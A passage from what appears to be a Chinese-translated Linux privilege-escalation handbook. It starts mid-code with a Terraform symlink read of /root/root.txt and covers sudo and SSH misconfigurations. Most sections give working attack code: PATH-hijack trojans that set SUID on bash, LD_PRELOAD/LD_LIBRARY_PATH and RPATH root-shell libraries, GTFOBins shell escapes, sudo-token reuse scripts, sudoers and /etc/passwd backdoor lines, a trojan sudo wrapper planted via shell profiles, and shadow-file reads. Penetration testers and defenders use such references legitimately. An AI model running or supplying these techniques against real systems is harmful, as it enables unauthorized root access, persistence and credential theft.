```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform 会解析符号链接，并将实际的 `/root/root.txt` 复制到攻击者可读的目标位置。也可以用同样的方法通过预先创建目标符号链接来**写入**特权路径（例如，将 provider 的目标路径指向 `/etc/cron.d/` 内部）。

### requiretty / !requiretty

在一些较旧的发行版上，sudo 可能配置了 `requiretty`，要求 sudo 只能从交互式 TTY 运行。如果设置了 `!requiretty`（或未设置该选项），则可从反向 shell、cron 作业或脚本等非交互式上下文执行 sudo。

```bash
Defaults !requiretty
```

这本身并不是直接漏洞，但它扩大了无需完整 PTY 即可滥用 sudo 规则的场景范围。

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / 不安全的 secure_path → PATH 劫持

如果 `sudo -l` 显示 `env_keep+=PATH`，或 `secure_path` 中包含攻击者可写的条目（例如 `/home/<user>/bin`）， sudo 允许执行的目标中未限定路径的外部命令可能会被同名命令遮蔽。<sup>[[3]](#references)</sup> 如果有效的 `secure_path` 未设置，也值得检查 **是否** sudo 命令环境保留了由调用者控制的 `PATH`，也值得检查；未设置本身并不能证明情况确实如此。先阅读获准执行的脚本，但不要运行它；然后核实确切的 RunAs 和参数规则、有效的命令搜索路径，以及是否存在包含该命令名称且位于搜索顺序靠前位置的可写、可遍历目录。身份验证、`NOEXEC`、shell 内建命令以及绝对命令路径都可能改变结果。

- 要求：有一条 sudo 规则（通常带有 `NOPASSWD`），可运行会在不使用绝对路径的情况下调用命令（`free`、`df`、`ps` 等）的脚本或二进制文件；并且有一个会被优先搜索的可写 PATH 条目。

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>通过 Sudo 执行跳转路径
**跳转**以读取其他文件或使用**符号链接**。例如，在 sudoers 文件中：_hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

如果使用了**通配符**（\*），就更容易了：

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**防护措施**：[https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Sudo 命令/SUID 二进制文件未指定命令路径

如果将**sudo 权限**授予单个命令，且**未指定路径**：_hacker10 ALL= (root) less_，你可以通过修改 PATH 变量来利用这一点

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

如果某个**suid**二进制文件**执行另一个命令时未指定其路径（请务必检查** _**strings**_ **命令查看可疑 SUID 二进制文件的内容）**，也可以使用这种技术。

[执行载荷的示例。](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>带命令路径的 SUID 二进制文件

如果**suid**二进制文件**执行另一个命令时指定了路径**，那么你可以尝试**导出一个函数**，并将其命名为 suid 文件调用的命令名。

例如，如果 suid 二进制文件调用 _**/usr/sbin/service apache2 start**_，你就需要尝试创建并导出该函数：

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

然后，当你调用 suid 二进制文件时，就会执行这个函数

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>自定义 SUID copy 封装程序

由 root 所有、接受源路径和目标路径的 SUID 工具，可能跨越两种不同的信任边界。如果它根据任一参数构造 shell 命令（例如，将拼接出的 `cp` 命令传给 `system()`），shell 元字符就可能执行另一条命令，并继承其有效权限。即使它在不经过 shell 的情况下安全地调用 `cp`，不受限制的目标路径也可能允许任意写入特权文件，例如 `/etc/passwd`。检查封装程序如何处理参数、有效 UID 的行为、目标路径限制，以及复制的文件是否保留了调用者可控的内容；仅凭普通的 `cp` 错误或 SUID 位，不能证明存在上述任何一种情况。在进行任何手动测试之前，先以被动方式枚举该二进制文件及其权限。

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>由 SUID 封装程序执行的可写脚本

自定义应用中常见的一种配置错误是：由 root 所有的 SUID 二进制封装程序会执行一个脚本，而低权限用户却可以写入该脚本。

典型模式：

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

如果 `/usr/local/bin/backup.sh` 可写，你可以在其中追加载荷命令，然后执行 SUID 封装程序：

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

快速检查：

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

这种攻击路径在 `/usr/local/bin` 中提供的“维护”/“备份”封装程序里尤其常见。

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD 和 **LD_LIBRARY_PATH**

**LD_PRELOAD** 环境变量用于指定一个或多个共享库（.so 文件），让加载器在加载其他所有库之前先加载它们，包括标准 C 库（`libc.so`）。这个过程称为预加载库。

但是，为了维护系统安全并防止此功能遭到利用，尤其是针对 **suid/sgid** 可执行文件，系统会强制执行以下条件：

- 对于真实用户 ID（_ruid_）与有效用户 ID（_euid_）不匹配的可执行文件，加载器会忽略 **LD_PRELOAD**。
- 对于带有 suid/sgid 的可执行文件，只会预加载标准路径下同时带有 suid/sgid 的库。

如果你能够使用 `sudo` 执行命令，并且 `sudo -l` 的输出包含 **env_keep+=LD_PRELOAD** 语句，就可能发生权限提升。此配置允许 **LD_PRELOAD** 环境变量持续生效，即使使用 `sudo` 运行命令时也会被识别，从而可能以提升后的权限执行任意代码。<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

另存为 **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

然后使用以下命令**编译它**：

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

最后，运行以下命令**提升权限**

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> 如果攻击者控制了 **LD_LIBRARY_PATH** 环境变量，也可以利用类似的提权方式，因为攻击者能控制搜索库文件的路径。

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID 二进制文件 – .so 注入

遇到权限设置为 **SUID** 且看起来异常的二进制文件时，最好检查它是否正确加载了 **.so** 文件。可以运行以下命令进行检查：<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

例如，遇到类似 _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT（没有那个文件或目录）"_ 的错误，表明可能存在可利用之处。

要利用这一点，可以创建一个 C 文件，例如 _"/path/to/.config/libcalc.c"_，并在其中写入以下代码：

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

这段代码编译并执行后，会尝试通过更改文件权限并以提升后的权限启动 shell 来提升权限。

使用以下命令将上述 C 文件编译为共享对象（.so）文件：

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

最后，运行受影响的 SUID 二进制文件应会触发漏洞利用，从而可能导致系统遭到入侵。

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>共享对象劫持

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

现在，我们已经找到一个会从可写目录加载库的 SUID 二进制文件，接下来就在该目录中创建所需名称的库：

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

如果出现类似以下错误

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

这意味着你生成的库需要包含一个名为 `a_function_name` 的函数。

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) 是一份经过整理的 Unix 二进制文件列表，攻击者可以利用其中的程序绕过本地安全限制。[**GTFOArgs**](https://gtfoargs.github.io/) 也有类似用途，但适用于你**只能注入参数**的情况。

该项目收录了 Unix 二进制文件的合法功能，利用这些功能可以逃离受限 shell、提升或维持更高权限、传输文件、启动绑定 shell 和反向 shell，以及执行其他后渗透任务。

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

如果你可以访问 `sudo -l`，就可以使用工具 [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) 检查是否能找到利用任何 sudo 规则的方法。

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>重用 Sudo 令牌

如果你拥有 **sudo 访问权限**但没有密码，可以通过**等待 sudo 命令执行，然后劫持会话令牌**来提升权限。<sup>[[18]](#references)</sup>

提升权限的要求：

- 你已经以用户“_sampleuser_”的身份获得了一个 shell
- “_sampleuser_”在**过去 15 分钟内** **使用过 `sudo`** 执行某些操作（默认情况下，这就是 sudo 令牌的有效时长；该令牌允许我们使用 `sudo`，而无需输入密码）
- `cat /proc/sys/kernel/yama/ptrace_scope` 的结果为 0
- 可以使用 `gdb`（你能够上传它）

（你可以通过 `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` 临时启用 `ptrace_scope`，也可以永久修改 `/etc/sysctl.d/10-ptrace.conf`，并将 `kernel.yama.ptrace_scope = 0` 设为其值）

如果满足所有这些要求，**你就可以使用以下方法提升权限：** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **第一个漏洞利用脚本**（`exploit.sh`）会在 _/tmp_ 中创建二进制文件 `activate_sudo_token`。你可以用它在当前会话中**激活 sudo 令牌**（不会自动获得 root shell，需要执行 `sudo su`）：

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **第二个漏洞利用脚本**（`exploit_v2.sh`）会在 _/tmp_ 中创建一个 sh shell，**其所有者为 root，并设置了 setuid 位**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **第三个漏洞利用脚本**（`exploit_v3.sh`）会**创建一个 sudoers 文件**，使**sudo 令牌永久有效，并允许所有用户使用 sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<用户名>

如果你对该文件夹或其中任何已创建的文件具有**写入权限**，就可以使用二进制程序 [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) 来**为指定用户和 PID 创建 sudo 令牌**。\
例如，如果你可以覆盖文件 _/var/run/sudo/ts/sampleuser_，并且有一个以该用户身份运行、PID 为 1234 的 shell，就可以无需知道密码，执行以下操作来**获得 sudo 权限**：

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### <span class="translation-source-anchor" id="etcsudoers-etcsudoersd"></span>/etc/sudoers、/etc/sudoers.d

文件 `/etc/sudoers` 以及 `/etc/sudoers.d` 中的文件用于配置哪些用户可以使用 `sudo`，以及如何使用。这些文件**默认只有 root 用户和 root 组可以读取**。\
**如果**你可以**读取**此文件，就可能**获取一些有用的信息**；如果可以**写入**任何文件，就能够**提升权限**。

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

如果你有写入权限，就可以滥用此权限

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

滥用这些权限的另一种方式：

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

除了 `sudo` 二进制程序之外，还有一些替代方案，例如 OpenBSD 的 `doas`；记得检查其配置文件 `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

如果 `doas` 允许使用编辑器或解释器，请检查类似 GTFOBins 的逃逸方法：

```bash
doas vim
:!/bin/sh
```

如果允许通过 `doas` 以 root 身份运行最初基于 Python 的 `dstat`，也值得检查其插件路径。其[手册](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1)和[源代码](https://github.com/dstat-real/dstat/blob/master/dstat)将`/usr/share/dstat/`和`/usr/local/share/dstat/`列为`dstat_*.py`插件的存放位置。如果当前用户可以写入并搜索已安装版本实际使用的位置，那么选定的插件可能会以`doas`的 RunAs 身份运行。请确认生效的规则、该版本中的插件查找方式、目录和父目录的权限或 ACL，以及调用者是否能选择插件；仅有`dstat`规则或可写目录只能作为线索。其他`dstat`实现可能使用不同的插件系统。被动检查元数据，不要加载插件。

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo 劫持

如果你知道某个**用户通常会连接到一台机器并使用`sudo`** 提升权限，而你已经在该用户上下文中获得了 shell，那么你可以**创建一个新的 sudo 可执行文件**，使其以 root 身份执行你的代码，然后再执行用户的命令。接着，**修改该用户上下文中的 $PATH**（例如在 .bash_profile 中添加新路径），这样用户执行 sudo 时，就会运行你创建的 sudo 可执行文件。

请注意，如果用户使用的是其他 shell（而非 bash），你需要修改其他文件来添加新路径。例如，[sudo-piggyback](https://github.com/APTy/sudo-piggyback) 会修改`~/.bashrc`、`~/.zshrc`和`~/.bash_profile`。你可以在[bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)中找到另一个示例

或者运行类似以下命令：

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>共享库

### ld.so

文件`/etc/ld.so.conf`指明了**加载的配置文件所在的位置**。通常，该文件包含以下路径：`include /etc/ld.so.conf.d/*.conf`

这意味着系统会读取`/etc/ld.so.conf.d/*.conf`中的配置文件。这些配置文件**指向其他文件夹**，系统会在这些文件夹中**搜索** **库**。例如，`/etc/ld.so.conf.d/libc.conf`的内容是`/usr/local/lib`。**这意味着系统会在`/usr/local/lib`中搜索库**。

如果出于某种原因，**用户对**以下任一位置具有写入权限：`/etc/ld.so.conf`、`/etc/ld.so.conf.d/`、`/etc/ld.so.conf.d/`中的任意文件，或`/etc/ld.so.conf.d/*.conf`配置文件中指定的任意文件夹，那么该用户可能能够提升权限。\
请查看以下页面，了解**如何利用此配置错误**：


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

将该库复制到`/var/tmp/flag15/`后，程序会根据`RPATH`变量的指定，使用此位置中的库。

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

然后在`/var/tmp`中创建一个恶意库，并使用`gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>功能

Linux capabilities（功能）可向进程提供**一部分可用的 root 权限**。这实际上将 root **权限拆分为更小且各自独立的单元**。随后可以将这些单元分别授予各个进程。这样一来，权限总集就会缩小，从而降低遭受利用的风险。\
阅读以下页面，**进一步了解 capabilities 及其滥用方式**：


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>目录权限

对于目录，**“执行”位**表示受影响的用户可以使用“**cd**”进入该文件夹。\
**“读取”** 位表示用户可以**列出** **文件**，而 **“写入”** 位表示 用户可以**删除**并**创建**新的**文件**。

## <span class="translation-source-anchor" id="acls"></span>ACL

访问控制列表（ACL）是自主权限控制的第二层，能够**覆盖传统的 ugo/rwx 权限**。这些权限允许针对特定用户授予或拒绝访问权限，这些用户既不是文件所有者，也不属于相应组，从而加强了对文件或目录访问的控制。这种级别的**细粒度控制可实现更精确的访问管理**。更多详情请见[**此处**](https://linuxconfig.org/how-to-manage-acls-on-linux)。<sup>[[19]](#references)</sup>

**授予**用户“kali”对某个文件的读取和写入权限：

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**查找**系统中带有特定 ACL 的文件：

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers drop-in 文件中的隐藏 ACL 后门

一种常见的错误配置是：`/etc/sudoers.d/` 中由 root 所有、权限模式为 `440` 的文件，仍通过 ACL 向低权限用户授予写入权限。

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

如果看到类似 `user:alice:rw-` 的条目，该用户便可追加 sudo 规则，尽管权限模式位看起来限制严格：

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

这是影响很大的 ACL 持久化/提权路径，因为在只检查 `ls -l` 的审查中很容易被忽略。

## <span class="translation-source-anchor" id="open-shell-sessions"></span>打开的 shell 会话

跨用户访问 GNU Screen 取决于**正在运行的会话配置和 ACL**，而不只是其版本。[GNU Screen 文档](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html)指出，程序必须在构建时启用多用户支持；`multiuser on` 以及 `acladd` 或适当的 `aclchg` 授权，可允许另一用户连接。[手册还要求设置 setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html)，以便查找跨用户会话。仅凭一个可见的 root 所有的套接字或一个 SUID `screen` 二进制文件，并不能证明存在可连接的 root shell。在将其视为提权途径之前，请确认实时会话已启用多用户模式、当前用户拥有有效的输入/命令权限，并且该会话中的 shell 以特权所有者身份运行。

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>劫持 screen 会话

**列出 screen 会话**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![劫持 screen 会话 - 套接字位置（某些系统会将其中一个位置作为另一个位置的符号链接）：ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**连接到会话**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>劫持 tmux 会话

这是**旧版 tmux**中的一个问题。我无法以非特权用户身份劫持由 root 创建的 tmux（v2.1）会话。

**列出 tmux 会话**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![套接字位置（某些系统会将其中一个位置作为另一个位置的符号链接）- 劫持 tmux 会话：tmux -S /tmp/dev sess ls 使用该套接字列出会话；你可以在该套接字上启动 tmux 会话……](<../../images/image (837).png>)

**连接到会话**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

查看 HTB 的 **Valentine 靶机**示例。

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL 可预测 PRNG - CVE-2008-0166

在历史漏洞期内，使用受影响的 Debian 或其衍生版 OpenSSL 构建版本生成的密钥，其随机性可能可预测；主机当前的发行版或已修补的 OpenSSL 版本，并不能说明旧密钥是如何生成的。使用适当的历史黑名单及其来源信息检查**特定密钥**。Debian 的 [`ssh-vulnkey` 手册](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html)介绍了如何检查公钥和 `authorized_keys`，而 [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1)记录了 OpenSSL 修复信息。特权帐户的 `authorized_keys` 中存在条目，只有在对应的私钥可恢复，且当前生效的 SSH 策略仍允许该帐户使用此密钥时，才是权限提升的线索；弱**主机**密钥本身并不是登录凭据。替换已泄露的密钥，并删除其旧授权。

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH 中值得关注的配置项

- **PasswordAuthentication：** 指定是否允许使用密码进行身份验证。上游 OpenSSH 的默认值为 `yes`；发行版配置可能会覆盖此设置。
- **PubkeyAuthentication：** 指定是否允许使用公钥进行身份验证。默认值为 `yes`。
- **PermitEmptyPasswords**：启用密码身份验证时，此项指定服务器是否允许使用空密码字符串的帐户登录。默认值为 `no`。

### <span class="translation-source-anchor" id="login-control-files"></span>登录控制文件

这些文件会影响哪些人可以登录以及登录方式：

- **`/etc/nologin`**：如果该文件存在，则会阻止 root 以外的用户登录，并显示其中的消息。
- **`/etc/securetty`**：限制 root 可以登录的位置（TTY 允许列表）。
- **`/etc/motd`**：登录后的横幅（可能泄露环境或维护相关信息）。

### PermitRootLogin

指定 root 是否可以通过 SSH 登录。上游 OpenSSH 的默认值是 `prohibit-password`；发行版配置可能会覆盖此设置。可能的取值：

- `yes`：root 可以使用密码和私钥登录
- `without-password` 或 `prohibit-password`：root 只能使用私钥登录
- `forced-commands-only`：root 只能使用私钥登录，且必须指定 commands 选项
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>受信任的 SSH 用户证书颁发机构

`TrustedUserCAKeys` 指定 sshd 信任的公钥，这些公钥用于签署**用户**证书。如果权限较低的用户可以读取相应的 CA 私钥，请检查谁可以获取证书，以及该证书可以用于验证哪些账户主体。`AuthorizedPrincipalsFile` 或 `AuthorizedPrincipalsCommand` 可以限制可接受的名称；如果两者都未配置，证书必须包含目标账户名称。`PermitRootLogin prohibit-password` 会阻止 root 使用密码进行身份验证，但仍可能允许通过证书进行身份验证。仅发现密钥路径并不能证明可以访问：请确认公钥/私钥对、有效的 `Match` 规则、账户策略、密钥口令、吊销状态以及可接受的签名算法。枚举输出中不要包含私钥内容。请参阅[OpenSSH 服务器配置手册](https://man.openbsd.org/sshd_config#TrustedUserCAKeys)。

如果特权委派规则允许当前用户以密钥所有者的身份调用不受限制的[证书签署程序，例如 `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s)，那么即使当前用户**无法读取** CA 私钥，也可能使用该私钥。请将允许执行的确切命令和参数，与签署账户对密钥的访问权限、有效 sshd 配置所信任的公 CA、目标账户所接受的主体、证书有效期以及该账户的登录策略结合起来核实。仅有委派的签署命令或受信任的 CA 文件，并不能证明可以访问其他账户；被动枚举期间不要签署测试证书。

有关单独的账户级 CA 信任路径，请参阅[SSH 证书主体分隔符混淆](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion)。

### AuthorizedKeysFile

指定包含可用于用户身份验证的公钥的文件。它可以包含 `%h` 之类的令牌，该令牌会被替换为主目录。**可以指定绝对路径**（以 `/` 开头），也可以指定**相对于用户主目录的路径**。例如：

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

该配置表示：如果你尝试使用用户“**testusername**”的**私钥**登录，SSH 会将该密钥对应的公钥与 `/home/testusername/.ssh/authorized_keys` 和 `/home/testusername/access` 中的公钥进行比对。

### ForwardAgent/AllowAgentForwarding

SSH 代理转发允许你**使用本地 SSH 密钥，而不必将密钥留在**（没有口令!保护的）服务器上。这样，你就可以通过 SSH **跳转** **到一台主机**，然后从那里**再跳转到另一台**主机 **使用**位于**初始主机**上的**密钥**。

你需要在 `$HOME/.ssh.config` 中按如下方式设置此选项：

```
Host example.com
  ForwardAgent yes
```

请注意，如果每次用户跳转到另一台计算机时 `Host` 都是 `*`，该主机就能访问这些密钥（这是一个安全问题）。

文件 `/etc/ssh_config` 可以**覆盖**此**选项**，并允许或拒绝此配置。\
文件 `/etc/sshd_config` 可以通过关键字 `AllowAgentForwarding` **允许**或**拒绝** ssh-agent 转发（默认允许）。

如果你发现某个环境中配置了 Agent 转发，请阅读以下页面，因为**你或许可以利用它提升权限**：


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>有趣的文件

### <span class="translation-source-anchor" id="profiles-files"></span>配置文件

文件 `/etc/profile` 和 `/etc/profile.d/` 下的文件都是**用户启动新 shell 时执行的脚本**。因此，如果你能**写入或修改其中任何一个文件，就可以提升权限**。

```bash
ls -l /etc/profile /etc/profile.d/
```

如果发现任何可疑的配置脚本，应检查其中是否包含**敏感信息**。

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow 文件

根据操作系统的不同，`/etc/passwd` 和 `/etc/shadow` 文件可能使用不同的名称，也可能存在备份。因此，建议**找到所有这些文件**并**检查是否可以读取**，以查看文件中**是否包含哈希值**：

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

有时，你可以在 `/etc/passwd`（或等效文件）中找到**密码哈希**

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>可写的 /etc/passwd

首先，使用以下任一命令生成密码。

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

然后添加用户 `hacker`，并设置生成的密码。

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

例如：`hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

现在，你可以使用 `su` 命令，并输入 `hacker:hacker`

或者，你可以使用以下几行命令添加一个没有密码的虚拟用户。\
警告：这可能会降低当前计算机的安全性。

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

注意：在 BSD 平台上，`/etc/passwd` 位于 `/etc/pwd.db` 和 `/etc/master.passwd` 中；此外，`/etc/shadow` 更名为 `/etc/spwd.db`。

你应该检查是否可以**写入某些敏感文件**。例如，你能否写入某个**服务配置文件**？

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

例如，如果计算机正在运行 **tomcat** 服务器，并且你可以**修改 /etc/systemd/ 中的 Tomcat 服务配置文件，** 那么你就可以修改以下几行：

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

下次启动 tomcat 时，你的后门就会执行。

### <span class="translation-source-anchor" id="check-folders"></span>检查目录

